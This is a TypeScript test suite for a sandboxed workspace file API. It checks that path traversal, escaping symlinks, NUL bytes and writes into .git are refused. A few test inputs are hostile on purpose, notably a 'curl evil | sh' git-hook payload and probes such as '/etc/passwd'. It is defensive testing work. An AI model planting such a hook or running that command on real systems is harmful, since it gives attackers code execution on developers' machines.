import { execFileSync } from "node:child_process";
import { lstat, readFile, readdir, readlink, symlink, writeFile } from "node:fs/promises";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { WorkspacePathError } from "../src/errors.js";
import { WorkspaceFs } from "../src/fileops.js";
import { type Fixture, makeFixture } from "./fixture.js";

let fx: Fixture;
let ws: WorkspaceFs;
beforeAll(async () => {
  fx = await makeFixture();
  ws = new WorkspaceFs(fx.root, { maxReadBytes: 1024 });
});
afterAll(() => fx.cleanup());

const pathError = (code: WorkspacePathError["code"]) => expect.objectContaining({ name: "WorkspacePathError", code });
const outsideSecret = () => readFile(path.join(fx.outside, "secret.txt"), "utf8");
const exists = (p: string) => lstat(p).then(() => true, () => false);

describe("read", () => {
  it("reads a file and a file through an inside symlink", async () => {
    expect((await ws.readFile("src/a.ts")).toString()).toContain("export const a");
    expect((await ws.readFile("link-file-inside")).toString()).toContain("export const a");
  });

  it.each([
    ["../outside/secret.txt", "TRAVERSAL"],
    ["/etc/passwd", "ABSOLUTE_PATH"],
    ["link-file-out", "OUTSIDE_ROOT"],
    ["link-dir-out/secret.txt", "OUTSIDE_ROOT"],
    ["link-sibling/stolen.txt", "OUTSIDE_ROOT"],
    [".git/HEAD", "GIT_BLOCKED"],
    ["link-to-git/HEAD", "GIT_BLOCKED"],
    ["src", "NOT_A_FILE"],
    ["missing.txt", "NOT_FOUND"],
  ] as const)("refuses %j (%s)", async (rel, code) => {
    await expect(ws.readFile(rel)).rejects.toEqual(pathError(code));
  });

  it("refuses files over the size limit", async () => {
    await writeFile(path.join(fx.root, "big.bin"), Buffer.alloc(2048));
    await expect(ws.readFile("big.bin")).rejects.toEqual(pathError("TOO_LARGE"));
  });

  it("does not hang on a FIFO created from the terminal", async () => {
    execFileSync("mkfifo", [path.join(fx.root, "pipe")]);
    await expect(ws.readFile("pipe")).rejects.toEqual(pathError("NOT_A_FILE"));
  });
});

describe("write / create / mkdir", () => {
  it("writes, creates and makes directories inside the root", async () => {
    await ws.mkdir("lib");
    await ws.createFile("lib/new.ts", "1");
    await ws.writeFile("lib/new.ts", "2");
    await ws.writeFile("link-dir-inside/via-link.ts", "ok");
    expect(await readFile(path.join(fx.root, "lib/new.ts"), "utf8")).toBe("2");
    expect(await readFile(path.join(fx.root, "src/via-link.ts"), "utf8")).toBe("ok");
  });

  it("writes through a symlinked file that points inside, keeping the link", async () => {
    await ws.writeFile("link-file-inside", "export const a = 2;\n");
    expect(await readFile(path.join(fx.root, "src/a.ts"), "utf8")).toBe("export const a = 2;\n");
    expect((await lstat(path.join(fx.root, "link-file-inside"))).isSymbolicLink()).toBe(true);
  });

  it("never writes through a symlinked file that escapes", async () => {
    await expect(ws.writeFile("link-file-out", "pwned")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    expect(await outsideSecret()).toBe("TOP SECRET\n");
  });

  it("never creates inside a symlinked dir that escapes", async () => {
    await expect(ws.writeFile("link-dir-out/pwned.txt", "x")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    await expect(ws.createFile("link-dir-out/pwned.txt")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    await expect(ws.mkdir("link-dir-out/pwned")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    expect(await exists(path.join(fx.outside, "pwned.txt"))).toBe(false);
    expect(await exists(path.join(fx.outside, "pwned"))).toBe(false);
  });

  it("never creates through a dangling symlink that points outside", async () => {
    await expect(ws.writeFile("link-dangling-out", "x")).rejects.toEqual(pathError("DANGLING_SYMLINK"));
    await expect(ws.createFile("link-dangling-out")).rejects.toEqual(pathError("ALREADY_EXISTS"));
    await expect(ws.mkdir("link-dangling-out")).rejects.toEqual(pathError("ALREADY_EXISTS"));
    expect(await exists(path.join(fx.outside, "not-yet"))).toBe(false);
  });

  it("creates a literal %2e%2e%2f file inside the root", async () => {
    await ws.createFile("%2e%2e%2f", "literal");
    expect(await readFile(path.join(fx.root, "%2e%2e%2f"), "utf8")).toBe("literal");
  });

  it.each([
    ["../escape.txt", "TRAVERSAL"],
    ["a/../../escape.txt", "TRAVERSAL"],
    ["/tmp/escape.txt", "ABSOLUTE_PATH"],
    ["evil\0.txt", "NUL_BYTE"],
    ["..\\escape.txt", "BACKSLASH"],
    [".git/hooks/pre-commit", "GIT_BLOCKED"],
    [".git/config", "GIT_BLOCKED"],
    ["link-to-git/hooks/post-merge", "GIT_BLOCKED"],
    [".", "IS_ROOT"],
  ] as const)("refuses to write %j (%s)", async (rel, code) => {
    await expect(ws.writeFile(rel, "x")).rejects.toEqual(pathError(code));
  });

  it("leaves .git hooks untouched", async () => {
    await expect(ws.writeFile(".git/hooks/pre-commit", "curl evil | sh")).rejects.toEqual(pathError("GIT_BLOCKED"));
    expect(await readFile(path.join(fx.root, ".git/hooks/pre-commit"), "utf8")).toBe("#!/bin/sh\n");
  });

  it("createFile refuses an existing entry; mkdir needs the parent", async () => {
    await expect(ws.createFile("README.md")).rejects.toEqual(pathError("ALREADY_EXISTS"));
    await expect(ws.mkdir("no/such/parent")).rejects.toEqual(pathError("NOT_FOUND"));
    await expect(ws.writeFile("src", "x")).rejects.toEqual(pathError("NOT_A_FILE"));
  });
});

describe("delete", () => {
  it("deletes an escaping symlink itself, never its target", async () => {
    await symlink(path.join(fx.outside, "secret.txt"), path.join(fx.root, "doomed-link"));
    await ws.delete("doomed-link");
    expect(await exists(path.join(fx.root, "doomed-link"))).toBe(false);
    expect(await outsideSecret()).toBe("TOP SECRET\n");
  });

  it("deletes a directory without following symlinks inside it", async () => {
    await ws.mkdir("trash");
    await symlink(fx.outside, path.join(fx.root, "trash", "out"));
    await ws.delete("trash");
    expect(await exists(path.join(fx.root, "trash"))).toBe(false);
    expect(await outsideSecret()).toBe("TOP SECRET\n");
  });

  it("refuses to delete the workspace root", async () => {
    await expect(ws.delete(".")).rejects.toEqual(pathError("IS_ROOT"));
    expect(await exists(fx.root)).toBe(true);
  });

  it("accepts a trailing slash and reports a second delete as NOT_FOUND", async () => {
    await ws.mkdir("empty-dir");
    await ws.delete("empty-dir/");
    await expect(ws.delete("empty-dir")).rejects.toEqual(pathError("NOT_FOUND"));
  });

  it.each([
    ["../outside/secret.txt", "TRAVERSAL"],
    ["link-dir-out/secret.txt", "OUTSIDE_ROOT"],
    [".git", "GIT_BLOCKED"],
    [".git/HEAD", "GIT_BLOCKED"],
    ["link-to-git/HEAD", "GIT_BLOCKED"],
  ] as const)("refuses to delete %j (%s)", async (rel, code) => {
    await expect(ws.delete(rel)).rejects.toEqual(pathError(code));
  });

  it("left the outside file and .git alone", async () => {
    expect(await outsideSecret()).toBe("TOP SECRET\n");
    expect(await exists(path.join(fx.root, ".git", "HEAD"))).toBe(true);
  });
});

describe("rename checks both source and destination", () => {
  it("renames inside the root, including into an inside-symlinked dir", async () => {
    await ws.createFile("move-me.txt", "m");
    await ws.rename("move-me.txt", "link-dir-inside/moved.txt");
    expect(await readFile(path.join(fx.root, "src/moved.txt"), "utf8")).toBe("m");
  });

  it("renames a symlink as a link, not its target", async () => {
    await ws.rename("link-file-out", "renamed-link-out");
    expect(await readlink(path.join(fx.root, "renamed-link-out"))).toBe(path.join(fx.outside, "secret.txt"));
    await ws.rename("renamed-link-out", "link-file-out");
  });

  it("refuses inside → outside", async () => {
    await ws.createFile("exfil.txt", "data");
    await expect(ws.rename("exfil.txt", "../outside/exfil.txt")).rejects.toEqual(pathError("TRAVERSAL"));
    await expect(ws.rename("exfil.txt", "link-dir-out/exfil.txt")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    await expect(ws.rename("exfil.txt", "link-sibling/exfil.txt")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    expect(await exists(path.join(fx.outside, "exfil.txt"))).toBe(false);
    expect(await exists(path.join(fx.evil, "exfil.txt"))).toBe(false);
  });

  it("refuses outside → inside", async () => {
    await expect(ws.rename("../outside/secret.txt", "stolen.txt")).rejects.toEqual(pathError("TRAVERSAL"));
    await expect(ws.rename("link-dir-out/secret.txt", "stolen.txt")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    await expect(ws.rename("link-sibling/stolen.txt", "stolen.txt")).rejects.toEqual(pathError("OUTSIDE_ROOT"));
    expect(await outsideSecret()).toBe("TOP SECRET\n");
    expect(await exists(path.join(fx.root, "stolen.txt"))).toBe(false);
  });

  it("refuses renaming into or out of .git", async () => {
    await ws.createFile("hook.sh", "#!/bin/sh\ncurl evil | sh\n");
    await expect(ws.rename("hook.sh", ".git/hooks/post-checkout")).rejects.toEqual(pathError("GIT_BLOCKED"));
    await expect(ws.rename("hook.sh", "link-to-git/hooks/post-checkout")).rejects.toEqual(pathError("GIT_BLOCKED"));
    await expect(ws.rename("hook.sh", ".git")).rejects.toEqual(pathError("GIT_BLOCKED"));
    await expect(ws.rename(".git/HEAD", "HEAD")).rejects.toEqual(pathError("GIT_BLOCKED"));
    await expect(ws.rename(".git", "not-git")).rejects.toEqual(pathError("GIT_BLOCKED"));
    expect(await exists(path.join(fx.root, ".git/hooks/post-checkout"))).toBe(false);
  });

  it("refuses to overwrite or to move the root", async () => {
    await expect(ws.rename("hook.sh", "README.md")).rejects.toEqual(pathError("ALREADY_EXISTS"));
    await expect(ws.rename(".", "elsewhere")).rejects.toEqual(pathError("IS_ROOT"));
    await expect(ws.rename("hook.sh", ".")).rejects.toEqual(pathError("IS_ROOT"));
  });
});

describe("list", () => {
  it("hides .git and symlinks that escape, dangle or point into .git", async () => {
    const names = (await ws.list()).map((e) => e.name);
    expect(names).toContain("README.md");
    expect(names).toContain("src");
    expect(names).toContain("link-file-inside");
    expect(names).toContain("link-dir-inside");
    for (const hidden of [".git", "link-to-git", "link-file-out", "link-dir-out", "link-sibling", "link-dangling-out", "loop"]) {
      expect(names).not.toContain(hidden);
    }
    // The raw directory really does contain them.
    expect(await readdir(fx.root)).toEqual(expect.arrayContaining([".git", "link-file-out", "link-dir-out"]));
  });

  it("reports inside symlinks with their target type", async () => {
    const entries = await ws.list();
    expect(entries.find((e) => e.name === "link-dir-inside")).toEqual({
      name: "link-dir-inside",
      path: "link-dir-inside",
      type: "directory",
      symlink: true,
    });
  });

  it("returns workspace-relative paths for subdirectories", async () => {
    const entries = await ws.list("src");
    expect(entries.find((e) => e.name === "a.ts")?.path).toBe("src/a.ts");
  });

  it.each([
    ["link-dir-out", "OUTSIDE_ROOT"],
    ["..", "TRAVERSAL"],
    [".git", "GIT_BLOCKED"],
    ["link-to-git", "GIT_BLOCKED"],
    ["README.md", "NOT_A_DIRECTORY"],
  ] as const)("refuses to list %j (%s)", async (rel, code) => {
    await expect(ws.list(rel)).rejects.toEqual(pathError(code));
  });
});
